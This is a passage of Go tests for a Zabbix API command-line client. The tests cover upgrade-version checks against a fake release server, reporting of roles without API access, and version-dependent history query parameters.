	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { http.NotFound(w, r) }))
	defer srv.Close()
	old := githubReleaseAPI
	githubReleaseAPI = srv.URL
	defer func() { githubReleaseAPI = old }()
	out, err := runFake(t, &fakeZabbix{}, "upgrade", "--check")
	if err != nil || !strings.Contains(out, `"update_available": false`) || !strings.Contains(out, "no final release") {
		t.Fatalf("a 404 from the latest-release lookup must read as 'nothing to upgrade to': %v\n%s", err, out)
	}
}

func TestUpgradeCheckNeverCallsAnOlderReleaseAnUpdate(t *testing.T) {
	check := func(current, tag string) string {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			_, _ = w.Write([]byte(`{"tag_name":"` + tag + `","assets":[]}`))
		}))
		defer srv.Close()
		oldAPI, oldVer := githubReleaseAPI, version.Version
		githubReleaseAPI, version.Version = srv.URL, current
		defer func() { githubReleaseAPI, version.Version = oldAPI, oldVer }()
		out, err := runFake(t, &fakeZabbix{}, "upgrade", "--check")
		if err != nil {
			t.Fatal(err)
		}
		return out
	}
	if out := check("0.1.1", "v0.1.0"); !strings.Contains(out, `"update_available": false`) {
		t.Fatalf("0.1.0 is not an update to 0.1.1: %s", out)
	}
	if out := check("0.1.0-rc.1", "v0.1.0"); !strings.Contains(out, `"update_available": true`) {
		t.Fatalf("v0.1.0 is an update to its own rc.1: %s", out)
	}
	if out := check("0.1.0", "v0.1.0"); !strings.Contains(out, `"update_available": false`) {
		t.Fatalf("the same version is not an update: %s", out)
	}
}

func TestAuthCheckAndStatusSayWhenTheRoleHasNoAPIAccess(t *testing.T) {
	// Zabbix 8.0: a role with API access off (the default for new roles) can sign in,
	// then every method except the login ones is refused.
	refuse := func(c rpcCall) fakeReply {
		switch c.Method {
		case "user.checkAuthentication":
			return fakeReply{Result: `{"userid":"7","username":"agent"}`}
		case "user.get", "role.get":
			return fakeReply{RPCError: `No permissions to call "` + c.Method + `".`}
		}
		return fakeReply{}
	}
	out, err := runFake(t, &fakeZabbix{Handler: refuse, Version: "8.0.0", Context: "permissions: readonly"}, "auth", "check")
	if exitOf(err) != 8 || !strings.Contains(out, "no API access") || strings.Contains(out, "could not read this token") {
		t.Fatalf("auth check must say no API access and exit 8: %v\n%s", err, out)
	}
	out, err = runFake(t, &fakeZabbix{Handler: refuse, Version: "8.0.0", Context: "permissions: readonly"}, "auth", "status")
	if err != nil || !strings.Contains(out, `"api_access": false`) && !strings.Contains(out, `"api_access":false`) {
		t.Fatalf("auth status must show api_access false: %v\n%s", err, out)
	}
	// a working token shows api_access true
	ok := func(c rpcCall) fakeReply {
		if c.Method == "user.checkAuthentication" {
			return fakeReply{Result: `{"userid":"7","username":"agent"}`}
		}
		if c.Method == "user.get" {
			return fakeReply{Result: `[{"userid":"7"}]`}
		}
		return fakeReply{}
	}
	out, err = runFake(t, &fakeZabbix{Handler: ok, Context: "permissions: readonly"}, "auth", "status")
	if err != nil || !strings.Contains(out, `"api_access": true`) && !strings.Contains(out, `"api_access":true`) {
		t.Fatalf("auth status must show api_access true: %v\n%s", err, out)
	}
}

func TestHistoryAsksFor8_0TheFullValueOfBinaryAndJSONItemsOnly(t *testing.T) {
	item := func(vt string) func(rpcCall) fakeReply {
		return func(c rpcCall) fakeReply {
			if c.Method == "host.get" {
				return fakeReply{Result: `[{"hostid":"10","host":"web1","name":"web1"}]`}
			}
			if c.Method == "item.get" {
				return fakeReply{Result: `[{"itemid":"1","hostid":"10","key_":"j","value_type":"` + vt + `","hosts":[{"hostid":"10","host":"web1"}]}]`}
			}
			return fakeReply{}
		}
	}
	cases := []struct {
		version, vt string
		want        bool
	}{
		{"8.0.0", "6", true}, {"8.0.0", "5", true}, // cut to 64 KiB unless asked
		{"8.0.0", "0", false}, {"8.0.0", "4", false}, // 8.0 refuses the parameter for other types
		{"7.4.14", "6", false}, {"7.4.14", "5", false}, // 7.4 does not know it
	}
	for _, c := range cases {
		f := &fakeZabbix{Handler: item(c.vt), Version: c.version}
		if _, err := runFake(t, f, "get", "history", "--host", "web1", "--item", "j", "--since", "1h"); err != nil {
			t.Fatal(err)
		}
		calls := f.called("history.get")
		if len(calls) == 0 {
			t.Fatalf("%s type %s: no history.get", c.version, c.vt)
		}
		for _, h := range calls {
			v, has := h.Params["maxValueSize"]
			if has != c.want || (has && v != nil) {
				t.Errorf("%s type %s: maxValueSize present=%v value=%v, want present=%v (null)", c.version, c.vt, has, v, c.want)
			}
		}
	}
}
